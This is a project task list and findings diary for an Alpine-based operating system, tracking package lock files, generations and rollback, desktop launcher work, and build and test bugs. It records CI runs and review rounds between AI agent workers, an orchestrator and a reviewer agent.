- Status: [x] done 2026-12-26: pull request 53 squash-merged as ff9f8d5, reviewed by the other agent in several rounds, every finding resolved. Run 51989950498 on 6277f40 (T02.18 and F91 merged in) green, 50 of 50; the merge result is the tested tree outside plan/. Not verified: the refusal inside `build_commit` runs only in a unit test that CI skips (F79); commits that only the reflog holds are not looked at. Before: in review, pull request 53 (c28401f, contains main's code cd80a70). Run 51953371143 green, log and diff read by the orchestrator: `ci-list: 42 of 42`, `UKI identical`, diff.sh 35 ok, every clause met, the `/etc/.gitignore` of X22 included (F78). Conflicts with pull request 49: the later of the two merges main first. Review by the other agent 2026-12-26 at c28401f: change requested, confirmed in the code: where an older installer has committed a secret, every new generation keeps it, because the commit starts from the whole last tree. Decided: `ao` refuses like `rang apply`, with the remedy, and the commit builder refuses such a tree. Back with the worker. Second round at 23314a5: the reviewer has the finding resolved; open: a green run with main (ea0b6a1) merged in. Run 51968073690 on 23314a5: 44 of 45, red only on F87, not counted; next: main and the fix of F87 merged in. Review at 2e3346e (main and F87 merged in): nothing open; run 51974726202 under way. Run 51974726202 on 2e3346e: 47 of 48, red only on F91, not counted; runs again with that fix. Run 51982515294 on 1af781f green, 48 of 48. T02.18 has landed since and touches the same history of /etc: 6277f40 has main and the capped F91 merged in, run 51989950498; to be merged after pull request 58. Re-check of 6277f40 by the other agent: no objection, the combined run is the gate. Main run 51997701698 on ff9f8d5 green, 50 of 50.
- Depends: T05.11
- Done-check: on an installed disk: a clean system prints nothing and exits 0; each of (a) an uncommitted `/etc` edit, (b) a package added with plain `apk add` bypassing `ao`, (c) a modified file under `/usr` is reported in its own section and the exit code is 1; a secret file (`/etc/shadow`, an SSH host key) staged by mistake is reported as an error; the `/etc/.gitignore` of X22 is in place.
- Out of scope: fixing drift automatically.

### T05.12 Generations: `rang generations`, `rang rollback <gen>`, package cache of the last N [M2]
Generations: `rang generations`, `rang rollback <gen>`, package cache of the last N (ruling 1.32, X22). Detail: `plan/design/00-cross-area.md` X22 and `plan/design/05-software.md`.
- Status: [~] with a worker since 2026-12-26 (branch task/T05.12), with part (b) of F90. First CI run 52002171993 on 9ab5b7b under way. Run 52002171993 on 9ab5b7b green at the first attempt, 51 of 51, log read by the orchestrator: every line of the Done-check, F90 (b) included. In review: pull request 62. Conflicts with T04.6 (pull request 61) in two lists; whichever comes second takes the other in, with a test of the watcher and a rollback together. Review of 9ab5b7b: two blockers in the recovery of a stopped rollback, both traced by the orchestrator and back with the worker: the note is dropped when any other commit was made meanwhile, and the way back does not rebuild the boot image when only its inputs differ. An audit of the order of the writes comes with them. The corrections are on the branch: run 52022107327 on 9ca6b21 under way. Review of 9ca6b21: both blockers settled; a new one, with the worker: a lock of the branch is taken for ours when it is empty. Run 52022107327 on 9ca6b21: 52 of 52 tests; its job publish is red only because the branch has the site checker from before F80. Next push: main and the ownership of the branch locks.
- Depends: T05.11
- Done-check: on an installed disk: three `ao` changes give three generations in `rang generations` (commit, date, summary of the package delta); `rang rollback <first>` with the NIC off restores the first package set exactly (`apk info -v` equals that generation's lock) and creates a new generation (history is never rewritten); the cache holds the packages of the last N=3 generations and `apk cache` stays within them after a fourth change; a rollback to a generation older than N without network fails with a message naming the missing packages.
- Out of scope: boot entries per generation (X22: none), user data.

### T05.11 `/etc/apk/world.lock` and `rang apply` [M2]
`/etc/apk/world.lock` and `rang apply` (ruling 1.32, X22). Detail: `plan/design/00-cross-area.md` X22 and `plan/design/05-software.md`.
- Status: [x] done 2026-12-25: pull request 28 squash-merged as 908c2f2 after six review rounds (review by the other agent: no remaining blocker at 107cb17; it ran the pkg tests with git available, the scratch-repository cases included). Evidence, run 51844406936 on 107cb17, `ci-list: 27 of 27`, apply.sh 43 ok: `Done-check 1a: after ao htop, /etc/apk/world.lock lists every installed package (the apk info -v set, dependencies included) as name=version with apk's checksum`; `Done-check 1b: the lock file is in the same /etc commit as world`; `Done-check 2a: world edited by hand (htop out, tree in), rang apply --commit removes htop, installs tree and rewrites the lock file to the installed set`; `Done-check 2b: world edited and committed by hand (figlet in), plain rang apply installs figlet, rewrites the lock file and commits it`; `Done-check 3: a second rang apply changes nothing (no new commit, no apk operation, no file touched)`; `Done-check 4a: ... refuses with exit 1 and changes nothing`; `Done-check 4b: ... unless --commit`. Limits recorded: a process killed inside the index section leaves index.lock, named by the next run; the scratch-repository unit tests are skipped in CI (no git in the build container); F72 (ao add, rm, try) stays open. To confirm on main's next run. History: [~] in review 2026-12-25: pull request 28 (fb683c6, a merge of main, the test in test/ci.d/T05.11.list, 474614c). CI run 51811140169 on 474614c green (second attempt; the first failed in installer-packages.sh, whose stub did not know the lock), log read by the orchestrator: `ci-list: 12 of 12`, apply.sh 26 ok with every Done-check clause as its own line (1a, 1b, 2a, 2b, 3, 4a, 4b), ao.sh 48 ok. Differences from the design: a `# world:` header in the lock; no confirmation in rang apply; a world file dropping a protected package is refused; versions recorded, not pinned. Not verified: rollback after apk fails half-way. The branch conflicts with main in lib.rs and the man page since T04.5 landed: the worker is merging main in. Waiting for the other agent's review. 2026-12-25: main merged in (ab5a9f9, run 51813744592 green); conflicts again since T06.1 landed, a second merge asked of the worker, with a check that the /etc commit of `ao claude-code` carries apk/world.lock. Later the same day: second merge of main (a2cc12f, 8153e04), run 51817400036 green per the worker (19 of 19; `ao claude-code`'s commit carries apk/world.lock). The other agent's review at 8153e04 requested two changes, both confirmed in the code by the orchestrator: the apply commit takes every newly dirty path (an edit of motd made meanwhile lands in it), and the restore paths (`unrecord`, `undo_apply`) drop their errors while `/etc` is reported as it was. Fix round with the worker. Second fix round pushed (aff943a, bfbe16b: commits built in a private index, restore errors reported); the other agent's re-review at bfbe16b leaves two cases, both confirmed in the source: `transaction_own` attributes the script-edited files (shells, passwd, group, shadow) to any package delta, so an independent staged edit to one of them is committed; `build_commit` reads HEAD three times, so a commit made in between is reverted. Third round with the worker. Third round pushed (c032b89: the parent commit read once, the staged cases); the other agent accepts those and leaves one case: an unstaged hand edit to a script-edited file (shells) or a hand-made file in an owned directory, made during the run, is still committed. Decision of the orchestrator 2026-12-25 (to be written into D05 by the same pull request): ownership of such paths is established by content (whole lines added or removed in shells for paths the transaction's packages own; in passwd, group and shadow for names the transaction's scripts mention; in owned directories only links to owned files and a short table of known script outputs); what cannot be established is left uncommitted and reported, never silently committed. Fourth round with the worker. Fourth head 804513e (the content rules): the other agent accepts the rules and their tests and leaves one issue: the bytes are classified at one read and `git add` reads the paths again, so an edit in between is committed unchecked. Direction: each path read once, those bytes written as a blob and entered in the private index (`hash-object`, `update-index --cacheinfo`), no `git add` from the worktree in a transaction's commit; plus the merge of main (conflict in cli/src/lib.rs). Same round, worker informed. Review rounds so far: five findings rounds on this pull request; the method's retry budget counts failed attempts at the Done-check, which passes; the rounds are a reviewer finding real cases at the commit boundary, each narrower than the last. Run 51834041907 on 804513e green (not a head to merge: the finding above stands). Head 381a611 (the content rules in cli/src/etcown.rs, the rule in D05, the merge of main, one read): run 51837470818 green, `ci-list: 27 of 27`, apply.sh 38 ok, ao.sh 48, agent.sh 32, `168 passed`; the orchestrator read the six new guest-test lines and checked that no `git add` of a path remains in pkg.rs. Stated limits posted on the pull request (a package-owned file edited by hand while apk writes it; a hand-made account named like a script word; a path staged after the read is unstaged; the undo paths overwrite a hand edit of the world file or its lock). Re-review asked. Review at 381a611: the one-read fix is accepted and that finding closed; one blocker left, confirmed: after the commit the repository's index is reset to the commit for the transaction's paths, so a version staged after the transaction looked, and different from the worktree, is lost. Direction: the index update becomes a critical section under git's own index lock, on a copy of the index, with the branch moved before the copy replaces the index; entries staged meanwhile are left and named. Sixth round with the worker. Head 107cb17 (152fedc, 107cb17): the index reset is gone; the branch and the index move together under git's own index.lock, on a copy of the index, an entry staged by somebody left as it is and named. Run 51844406936 green, `ci-list: 27 of 27`, apply.sh 43, ao.sh 48, agent.sh 32, `174 passed`; the orchestrator read `publish` (a failed ref update leaves the index unwritten). Limits posted: the scratch-repository unit tests print SKIPPED in CI (no git in the build container); no regression combines a staged entry with a failed ref update. Re-review asked. Noted by the worker: it overwrote patch1.py to patch4.py in the shared scratchpad, possibly another worker's scratch files. Confirmed on main: run 51849563151 on a8fec54 (which holds 908c2f2), test and publish success, `ci-list: 28 of 28`, apply.sh 43 ok; report published (gh-pages d80c075).
- Depends: T05.2
- Done-check: on an installed disk: after `ao htop`, `/etc/apk/world.lock` lists every installed package (`apk info -v` set, dependencies included) as `name=version` with checksums, in the same `/etc` commit as `world`; editing `/etc/apk/world` by hand then `rang apply` installs/removes to match and rewrites the lock; a second `rang apply` changes nothing (no new commit, no apk operation); `rang apply` refuses with exit 1 when `/etc` has uncommitted changes, unless `--commit`.
- Out of scope: rollback, rebuild, snapshots.

### T11.17 `rang update check|apply|status` as an `apk` wrapper [M4]
`rang update check|apply|status` as an `apk` wrapper against the two repositories (new, replaces T11.6) (D11.4, 09 D09.13/D09.14). Detail and decisions: `plan/design/11-distribution.md`.
- Status: [ ]
- Depends: T11.5 (ISO unaffected), T09.12 (project repo), T03.10 (dispatcher skeleton)
- Done-check: on an installed VM, `rang update check` reports a package available in a seeded project-repo branch without installing it (matches `apk upgrade --simulate`); `rang update apply` installs it and `apk info -e` confirms; pointing `/etc/apk/repositories` at a repo with a tampered index makes both commands fail with a signature error, not a silent install.
- Out of scope: `rollback` (retired, 09 R09.10).

### T11.18 Project apk repository publishing workflow [M4]
Project apk repository publishing workflow (new, D11.5 #2): builds and signs the repo (T09.12's key) for `stable` and `beta` branches on every merge to the packaging tree, publishes as static files. Detail and decisions: `plan/design/11-distribution.md`.
- Status: [ ]
- Depends: T09.12
- Done-check: CI publishes a test package to a test `beta` branch; a VM with `/etc/apk/repositories` pointed at it installs the package via `apk add`; the same VM pointed at `stable` does not see it.
- Out of scope: the update client (T11.17); Alpine's own repos (unaffected).

## M4 - v0.4: desktop pack

### T03.6 Desktop package set size [M5]
Desktop package set size (was "Desktop pack size", superseded mechanism, D03.11/D03.12). Detail and decisions: `plan/design/03-base-system.md`.
- Status: [ ]
- Depends: T01.3 (the live-medium variant switch; the pack container itself, X2, is retired for the installed system)
- Done-check: `apk add --simulate` and `apk info -s` of the `${PRODUCT_ID}-desktop` meta package's closure, with and without llvmpipe/radeonsi; installed-size delta recorded in this file (D03.11) as disk space, not xz pack size.
- Out of scope: the Wayland renderer (T07.7); sway itself (T08.3).

### T07.6 Launcher data, ranking, archive (D07.7, D07.8) [M5]
Launcher data, ranking, archive (D07.7, D07.8). Detail and decisions: `plan/design/07-views.md`.
- Status: [ ]
- Depends: T07.5
- Done-check: with a scripted usage log over 14 simulated days `vw list --ranked` order equals the scores; a view unused for 31 simulated days is in `archive/` with a commit; `vw restore` brings it back.
- Out of scope: the agent skill (T07.5); the Wayland renderer (T07.7).

### T08.3 Desktop variant boots to sway [M5]
Desktop variant boots to sway. Detail and decisions: `plan/design/08-session-ui.md`.
- Status: [ ]
- Depends: T03.6, T02.8
- Done-check: headless QEMU (`virtio-gpu`), session reaches sway, `swaymsg -t get_version` works, `foot` window opens, `grim /tmp/s.png` writes a non-empty PNG.
- Out of scope: real GPU.
- Note 2026-12-25 (ruling 1.36, D08.10): unchanged; what sway shows at session start (the launcher in place of an empty workspace) is T08.18.

### T05.1 Chromium launcher on the apps sysroot [M5]
Chromium launcher on the apps sysroot. Detail and decisions: `plan/design/05-software.md`.
- Status: [-] Retired (ruling 1.24/X21.6): Chromium launcher on the apps sysroot: Chromium is now a plain Alpine package installed with `apk` into the root (X21.6), not a sysroot/pack launcher.
- Depends: none
- Done-check: n/a
- Out of scope: n/a

### T07.7 Wayland renderer spike then build (D07.4) [M5]
Wayland renderer spike then build (D07.4). Detail and decisions: `plan/design/07-views.md`.
- Status: [ ]
- Depends: T07.3, T08.3
- Done-check: hello window of egui built in Alpine runs under sway in QEMU; size and RSS recorded here; then the 5 shipped views render and `grim` screenshots are committed.
- Out of scope: GPU performance.

### T08.4 Portals and boxed apps [M5]
Portals and boxed apps. Detail and decisions: `plan/design/08-session-ui.md`.
- Status: [ ]
- Depends: T08.3, T05.3
- Done-check: a box app opens a link in the host Chromium; `pw-cli ls Node` lists the PipeWire nodes; size delta of the portal set recorded.
- Out of scope: Flatpak.

### T08.5 Agent window and screenshot helpers [M5]
Agent window and screenshot helpers. Detail and decisions: `plan/design/08-session-ui.md`.
- Status: [ ]
- Depends: T06.2, T08.3, T03.10
- Done-check: from the sandbox `grim` and `swaymsg` fail (no socket); `rang shot --window` prompts the human and returns a PNG only after a yes; every call appears in syslog; `rang net login --json`, `rang clip read --json`, `rang clip write --json`, `rang win list --json`, `rang win act --json` and `rang win agent --json` each exit 0 with the documented fields (`test/run.sh` where possible).
- Out of scope: the broker itself.

### T08.6 Theme and contrast [M5]
Theme and contrast. Detail and decisions: `plan/design/08-session-ui.md`.
- Status: [~] with the other agent (a local branch, said on pull request 66, 2026-12-27). To take over: the interim colours of `rang session` (F93) and foot's `dim7=a9b4c6` (F98).
- Depends: T03.10
- Done-check: script computes WCAG contrast for every fg/bg pair of `os-dark`, `os-light`, high-contrast and exits non-zero under 7:1 for text pairs; `rang theme --json`, `rang theme contrast --json` and `rang ui scale 1.5 --json` each exit 0 with the documented fields (`test/run.sh` where possible).
- Out of scope: icon themes.

### T08.7 Keybinding table check [M5]
Keybinding table check. Detail and decisions: `plan/design/08-session-ui.md`.
- Status: [ ]
- Depends: T08.3, T03.10
- Done-check: `rang keys` output equals the table of D08.9 (checked by a diff against a docs file) and `swaymsg -t get_binding_state` shows no duplicate bindings.
- Out of scope: the desktop boot itself (T08.3); portals (T08.4).

### T08.18 Launcher on the desktop: resident process, key, foot-hosted skin, GUI and text programs (D08.10) [M5]
sway starts the launcher at session start and toggles it with the launcher key; until the surface skin exists it is the text skin in a floating foot; text programs open in foot, GUI programs in their own window (new 2026-12-25, ruling 1.36). Detail and decisions: `plan/design/08-session-ui.md` (D08.10).
- Status: [ ]
- Depends: T08.3, T08.14
- Done-check: headless QEMU with the desktop set (`test/smoke-desktop.sh` style): after sway is up `swaymsg -t get_tree` has one floating node with `app_id` ending `.launcher` and `grim` writes a PNG that `test/check-png.py` accepts as non-uniform at the card's place; `rang launcher toggle` removes the node and a second call brings it back; `swaymsg -t get_binding_state` and `rang keys` show the launcher binding (the key of Q08.5's answer) once; through the launcher, a text fixture opens a node with `app_id` `foot` running it (`pgrep -a foot` shows the argv after `--`, no `sh -c`), a `.desktop` fixture with `Terminal=false` opens a node with its own `app_id`, and one with a hostile `Exec` (`sh -c` absent, quotes, `%u`) starts with the argv of the Desktop Entry rules; the screenshot is added to the published report.
- Out of scope: the surface skin (T08.19); portals (T08.4); the agent window (T08.5); icons.

### T08.19 Launcher surface skin: layer surface, spike then build (D08.10) [M5]
The desktop skin of D08.10: a layer surface drawn in software, with the card, the fin and the motion of the mock-up; a spike first, and the foot-hosted skin stays if the budgets are missed (new 2026-12-25, ruling 1.36). Detail and decisions: `plan/design/08-session-ui.md` (D08.10).
- Status: [ ]
- Depends: T08.18, T08.6
- Done-check: spike: a layer surface that draws the card and takes the keyboard runs under headless sway in QEMU; binary size and RSS (`ps -o rss=`) are recorded in D08.10. Build: with a fullscreen foot open, `rang launcher show` followed by `grim` gives a PNG in which the card's pixels are present at the centre (a fixed-point colour check against the palette's card colour, in `os-dark` and `os-light`), and `swaymsg -t get_tree` shows no new window node (it is a layer surface); `rang launcher bench --show` reports key to first frame <= 50 ms; `stat -c %s` of the skin's binary or library <= 6291456 and RSS while shown <= 40000 kB; the two screenshots are added to the published report. If a budget is missed: the task ends with the foot-hosted skin still the default, the numbers in D08.10, and a finding.
- Out of scope: icons; blur behind the card; any GL path; changing the rows or keys (they are the core's).

### T08.20 Launcher look checks: contrast, reduced motion, high contrast, key table (D08.10) [M5]
The look rules of D08.10 as tests: the launcher's palette tokens in the contrast script, motion off, high contrast, and the launcher keys in `rang keys` (new 2026-12-25, ruling 1.36). Detail and decisions: `plan/design/08-session-ui.md` (D08.10).
- Status: [ ]
- Depends: T08.6, T08.18
- Done-check: the contrast script of T08.6 reads the launcher tokens from the palette file and exits non-zero when any text pair (foreground, muted, accent on background and card; foreground on the selected row) is under 7:1 or the console box line is under 3:1, in `os-dark`, `os-light` and high contrast (a planted `#777777` muted token makes it fail); `rang ui motion off --json` exits 0 and afterwards `rang launcher query --json --state` reports `"motion_ms":0`; with `rang theme contrast` the same state reports `"gradient":false`; `rang keys` prints the launcher rows of D08.9 and the key list of D08.10, checked by a diff against the docs file as in T08.7.
- Out of scope: new palette colours beyond D08.10's tokens; icon themes; a screen reader (v1.1, Q08.3).

## M5 - public beta

### T01.5 Telemetry policy page (`docs/telemetry.md`) stating D01.9 and pointing at the schema file (X12: the schema itself is written by T09.10) [M6]
Telemetry policy page (`docs/telemetry.md`) stating D01.9 and pointing at the schema file (X12: the schema itself is written by T09.10). Detail and decisions: `plan/design/01-product.md`.
- Status: [x] Done 2026-12-25, pull request 29 squash-merged (review by the other agent: no content blocker at 1701fa6; the merged head 01a5c73 adds only a merge of main, README.md with both sections kept as the reviewer asked). Evidence: VM run 51821052290 on 01a5c73 green, log read by the orchestrator, `ci-list: 22 of 22`, telemetry-doc.sh 14 ok and PASS: `plan/design/01-product.md, D01.9: 4 field classes`, each class found on the page with its fields (and a copy without it refused); `the page points at telemetry/schema.json (1 lines)`; README links the page. Left: F59 (contradictions between design sections on telemetry), an owner decision before T09.10. Confirmed on main: run 51824186017 on 3b06fe0, test and publish success, `ci-list: 22 of 22`, telemetry-doc 14 ok.
- Depends: T01.4
- Done-check: `docs/telemetry.md` lists every field class of D01.9 and `grep -c 'telemetry/schema.json' docs/telemetry.md` is >= 1.
- Out of scope: schema, client and backend (T09.10, T11.10).

### T07.8 Gallery repo, `vw install`, provenance and untrusted mode (D07.11), `vw lint --policy` [M6]
Gallery repo, `vw install`, provenance and untrusted mode (D07.11), `vw lint --policy`. Detail and decisions: `plan/design/07-views.md`.
- Status: [ ]
- Depends: T07.2
- Done-check: installing a gallery view stores `#! from`; its actions all prompt; `vw lint --policy` fails on a sample with `sh -c`.
- Out of scope: the `root` modifier and broker client (T07.9); the launcher ranking (T07.6).

### T07.9 `root` modifier and broker client (D07.9) [M6]
`root` modifier and broker client (D07.9). Detail and decisions: `plan/design/07-views.md`.
- Status: [ ]
- Depends: T06.2, T07.2
- Done-check: a `root` action reaches the broker with the argv and a view hash; without the broker it prints `not run: no broker`; `sudo` as a literal first word is a check error.
- Out of scope: the gallery (T07.8); the broker itself (T06.2).

### T09.10 `telemetry/schema.json` (X12) and the telemetry client with the allowlist and preview [M6]
`telemetry/schema.json` (X12) and the telemetry client with the allowlist and preview. Detail and decisions: `plan/design/09-security.md`.
- Status: [ ]
- Depends: T01.5, T04.10, T03.10
- Done-check: with telemetry off a network capture of a 10-minute session shows zero packets to the endpoint; with usage on, `rang telemetry show` output equals the bytes captured, and a payload with an extra field is dropped by the client test; on the `beta` channel the machine-class fields are absent from every payload (schema test); a simulated `stable` cohort below 20 installs is reported as "other", not its own row (R09.8).
- Out of scope: the telemetry policy text (01 T01.5); the backend (T11.10).

### T10.8 Release gate job (D10.6) and `docs/release.md` [M6]
Release gate job (D10.6) and `docs/release.md`. Detail and decisions: `plan/design/10-quality.md`.
- Status: [ ]
- Depends: T10.3, T10.4, T10.5, T10.6, T10.7, T11.5
- Done-check: a dry-run on a release branch lists all 10 conditions with pass/fail; a planted failure in any one blocks.
- Out of scope: fixing a failing condition (owned by the task that produces it); the release workflow itself (T11.5).

### T11.16 `rang bug`: a prefilled GitHub issue with `rang hw report` output after user review [M6]
`rang bug`: a prefilled GitHub issue with `rang hw report` output after user review. Added 2026-12-24
(ruling 1.23, QV15 b) as the v1.0 stand-in for the v1.1 `telemetryd`. Detail and decisions:
`plan/design/11-distribution.md` (D11.9).
- Status: [ ]
- Depends: T03.10, T03.8
- Done-check: `rang bug` builds a GitHub issue body from the current `rang hw report` output, shows it to the user for review and edit before anything is sent, and only opens the issue (browser or `gh issue create`) after an explicit confirm; declining leaves no network call made.
- Out of scope: any telemetry backend (T11.10).

### T11.11 Site and docs: mdBook, landing, man page generation [M6]
Site and docs: mdBook, landing, man page generation. Detail and decisions: `plan/design/11-distribution.md`.
- Status: [ ]
- Depends: T11.5
- Done-check: `mdbook build` exit 0 in CI; Pages publishes; `man -l` renders pages for `vw` and `Rang OS`; docs in the image < 1 MB (`du -sk`).
- Out of scope: the views/`vw` man-page content beyond generation (area 7); the hardware report docs generator (T10.9).

### T11.9 First-run view and `rang first-run` [M6]
First-run view and `rang first-run`. Detail and decisions: `plan/design/11-distribution.md`.
- Status: [ ]
- Depends: T01.5, T06.1, T07.3, T03.10
- Done-check: scripted run reaches the end in <= 8 screens; telemetry stays off when Enter is pressed at each screen (`rang telemetry status` prints `off`).
- Out of scope: the installer itself (T11.1, T11.3); the telemetry client (T09.10).

## M6 - v1.0

### T02.10 Hardware matrix for the boot chain (BootNext-less fallback, loader keys, Arrow Lake + recent AMD, BE200, firmware that ignores entries) [M7]
Hardware matrix for the boot chain (BootNext-less fallback, loader keys, Arrow Lake + recent AMD, BE200, firmware that ignores entries). Detail and decisions: `plan/design/02-boot-image.md`.
- Status: [ ]
- Depends: T02.7, T11.2
- Done-check: results table per machine (boot, Wi-Fi, Ethernet, rollback); a machine that fails is recorded with the quirk.
- Out of scope: the single reference-laptop report (T03.8); the hardware report tooling (T10.9).

### T10.9 Hardware report tooling: issue form, `rang hardware report`, `docs/hardware.md` generator [M7]
Hardware report tooling: issue form, `rang hardware report`, `docs/hardware.md` generator. Detail and decisions: `plan/design/10-quality.md`.
- Status: [ ]
- Depends: T11.8, T03.10
- Done-check: the command prints a markdown block with DMI model, kernel, firmware errors and no MAC addresses or serials (`grep -E '([0-9a-f]{2}:){5}'` empty); the generator turns two sample issues into a table.
- Out of scope: the `rang hw report` command itself (T03.8, area 3); the single reference-laptop report (T03.8).

## Post-1.0 backlog (v1.1)

### T04.9 TPM2 keyslot design (v1.1) [M8]
TPM2 keyslot design (v1.1). Detail and decisions: `plan/design/04-storage.md`.
- Status: [ ]
- Depends: T04.12 (was T04.3, retired by the re-design; 00-conflicts C2, applied 2026-12-24)
- Done-check: written design note with PCR policy and the update procedure (no A/B: a kernel-upgrade-driven UKI rebuild via `secureboot-hook`), reviewed.
- Out of scope: implementation.

### T09.8 TPM2 sealing and NV counter design (v1.1) [M8]
TPM2 sealing and NV counter design (v1.1). Detail and decisions: `plan/design/09-security.md`.
- Status: [ ]
- Depends: T04.9
- Done-check: design note reviewed.
- Out of scope: implementation.

### T11.10 `telemetryd` and client (v1.1) [M8]
`telemetryd` and client. Moved from M5 to the v1.1 backlog (ruling 1.23, QV15 b; `rang bug`, T11.16,
is the v1.0 stand-in). Detail and decisions: `plan/design/11-distribution.md` (D11.9).
- Status: [ ]
- Depends: T09.10
- Done-check: in docker, a valid payload is stored; a payload with an extra field gets 422; `forget` removes rows; the stored DB contains no IP (grep of the SQLite dump for the test client's address returns nothing); `--dry-run` prints exactly what a real send transmits (captured and diffed).
- Out of scope: the schema and client allowlist (T09.10, area 9); the policy text (T01.5).

### T10.16 Rang OS task suite: about 1,000 operations run in QEMU and checked automatically [M8]
Rang OS task suite: about 1,000 operations run in QEMU and checked automatically (ruling 1.33). Detail: `plan/notes/small-local-model.md` and `plan/design/10-quality.md`.
- Status: [ ]
- Depends: T10.14, T06.1
- Done-check: `test/tasks/` holds task files (goal in plain words, setup, a check command whose exit status is the verdict); a runner boots a fresh VM per batch, hands each goal to `smith` with a chosen backend, runs the check and writes a per-task pass/fail table plus totals and tokens used into the T10.14 run pages; a planted always-failing task shows as failed; two runs with the same backend and seed give the same verdicts on deterministic tasks.
- Out of scope: training any model, engram memory, ternary backbones (research note only).

## Diary

Open findings:
- F10 (major, task 2.5 -> area 2, B): pruned modules lack `nls_ascii`, so mounting the
  ESP from the initrd fails ("IO charset ascii not found"). Add it to modules.list or
  mount with `iocharset=utf8`. Found by W1 spike 2026-12-24.
  CLOSED 2026-12-24 by T02.12 (merge 60a93e9): before/after mount test, see T02.12.
- F11 (minor, build.sh, B): the final `chown -R` of `out/` to the host user makes `apk --root out/rootfs audit` refuse ("audit does not support usermode") unless run as root on a root-owned copy; done-checks that audit a finished build must chown back in a throwaway container. Found by T05.4, 2026-12-24.
- F12 (major, build.sh, B): a failed `cli` build (e.g. a DNS error during `apk add rust cargo`) was ignored by `rootfs()`, so `build.sh all` exited 0 with an image lacking `rang`/`ao`. Found by T02.1. CLOSED 2026-12-24 by the orchestrator: `cli || return 1`, every `apk add --no-cache` in build.sh returns on failure; a DNS failure now makes `all` exit 1 (seen), and a clean retry gives rc 0, `rang --help` in the VM, OS-READY 2.0 s.
- F13 (minor, build, B): the Alpine CDN lookups from the build container fail transiently (2 of 3 `build.sh all` runs on 2026-12-24 hit `DNS: transient error`). Fix with a retry wrapper around apk fetches, and in the long run the local repository of locked packages (D02.6, T02.2).
- F14 (major, plan gap, B, CLOSED by T03.12 2026-12-24): no M1 task gave core-vm a network: the harness boots with `-nic none` and core-vm has no DHCP client service, so T05.9's in-VM checks and T06.1 (Claude Code install) cannot run. Found by T05.9, 2026-12-24. Fix: new task T03.12 (M1); T06.1 depends on it.
- F15 (critical, build.sh, B): `cp -a overlay/.` kept the host uid 1000 on overlay files; since T08.8 uid 1000 is DEFAULT_USER, which then owned `/etc`, `/etc/init.d`, `/usr/bin`, `/init` (a trivial root escalation for the user and the agent). Found by the orchestrator 2026-12-24 while verifying T05.9. CLOSED the same day: build.sh chowns every overlay path to 0:0; in the VM `find / -xdev -user 1000` outside /home = 0, `touch /etc/init.d/x` as user -> Permission denied, OS-READY 1.8 s. Lesson for 10-quality: an ownership audit (no non-root file outside /home and /data) belongs in the image tests.
- F16 (minor, build.sh, B, open): `hwdrivers` is enabled in sysinit for every image, while 03 D03.2/D03.7 keep it (and `mdev`) to core-vm only; the variant split (T01.3/T03.9) must fix it. Found by the T03.12 worker 2026-12-24.
- F17 (minor, core-vm boot, B, open): with a NIC, `networking` waits for the DHCP lease in the boot runlevel (+3.5 s to OS-READY). Fine for tests; the installed system uses NetworkManager (T03.9), which must not block the login. Re-check in T10.7 budgets.
- F18 (major, orchestrator process, B, CLOSED 2026-12-24): the T03.12 worker left the checkout on its task branch; my `git merge task/T03.12` then ran on that branch (a no-op), the next heartbeats were committed there and `push main` pushed the stale local main, so the remote stayed at 056fb5e for two heartbeats. Fixed by fast-forwarding main to the task tip (linear, nothing lost) and pushing. Lesson: before a merge check `git branch --show-current` is main; worker briefs now say "end on main"; verify every push with `git ls-remote`.
- P1 (plan change, 2026-12-24, orchestrator): before briefing T05.2 its tasks.md text turned out to be the pre-re-design one (`/data/recipe`, replay), and its area-file Done-check needs an installed disk, which on the old dependency chain waited for Secure Boot (T02.15 -> T02.14 -> T02.7 -> T09.4) although Secure Boot is optional (ruling 1.23). Changes: T02.15 no longer depends on T02.14; T11.1 depends on T04.12, T02.15 (not T02.7); T04.13 depends on T11.1 and its `ao` half moved to T05.2; T05.2 depends on T04.13; T06.1 on T05.2. T05.2, T05.6, T06.1, T06.6, T06.8, T07.5 moved to M2; T09.2 to M1; T04.4, T08.1, T08.10 to M3; T02.7, T11.7, T04.7, T04.14, T04.11 to M4. The task tags are now the roadmap's M1-M7 (`[M8]` = v1.1 backlog), one numbering instead of two. `check-plan.py` ignores ids inside parentheses in Depends (they are notes). Critical path to M2: T04.12 -> T02.15 -> T11.1 -> T04.13 -> T05.2 -> T06.1.
- F19 (minor, plan, B, open): T01.3 "Variant switch in the recipe" and T02.8 "Variants in the recipe (`VARIANT`)" describe the same work; merge them when T01.3 is briefed.
- F20 (major, plan consolidation, B, CLOSED 2026-12-24 by P1): the regenerated tasks.md kept the pre-re-design Done-check of T05.2, T06.1 and T11.5 while the area files had new ones, and check-plan read task ids inside explanatory notes as dependencies (a false T04.13 <-> T05.2 cycle). Found by the orchestrator comparing every open task's Done-check with its area file (only these three differed). Lesson: the consolidation done-check needs a text diff of Depends/Done-check against the area files, not only id reciprocity.
- F21 (major, T04.12, B, CLOSED 2026-12-25): `os-data-init` treated any FAT partition with `\EFI\BOOT\BOOT*.EFI` as the boot medium, which is also true of a Windows or other-Linux disk: the installer could never install over another OS. Found by the orchestrator in review; fixed in e738df1 (see T04.12) with a test case for a foreign ESP. Also added: refuse a disk with a mounted or device-mapper-held partition.
- F22 (minor, test/mkinstalled.sh, B, CLOSED 2026-12-25): the helper inherited the 60 s command timeout while `apk add` into the target downloads about 120 MB; it failed on the orchestrator re-run. Fixed: `CMD_TIMEOUT` default 600 s in the helper.
- F23 (major, test/qemu.py, B, CLOSED 2026-12-25 in 09beacc): `run_capture` sent a command as one serial line; past the guest tty's 4096-byte canonical limit it was silently truncated. Found by the T02.15 worker; now sent in chunks of at most 2048 bytes.
- F24 (major, test/common.sh, B, CLOSED 2026-12-25 in e024434): the cleanup trap `docker kill` fails once the container has gone, and under `set -e` that replaced the exit status: `test/smoke-desktop.sh` printed PASS and exited 1 (every CI run would have been red). Found by the orchestrator re-running T10.13. Fixed with `|| true` in the trap.
- F25 (minor, test/qemu.py, B, CLOSED 2026-12-25 in e024434): run.json's sway/Chromium/page timings were host clock readings taken after the serial shell came up, so all read 25.4 s. They now come from the guest uptime carried by each SMOKE-STEP line (`guest_uptime_s`). Same commit: a fresh Chromium profile per boot (a second boot showed a "Restore pages?" bubble) and `--test-type` (no flag warning bar). Also a7da9f5/de901ae: the run date in the C locale (the host locale's calendar gave year 2569) and the QEMU container image tagged by test/Dockerfile's hash.
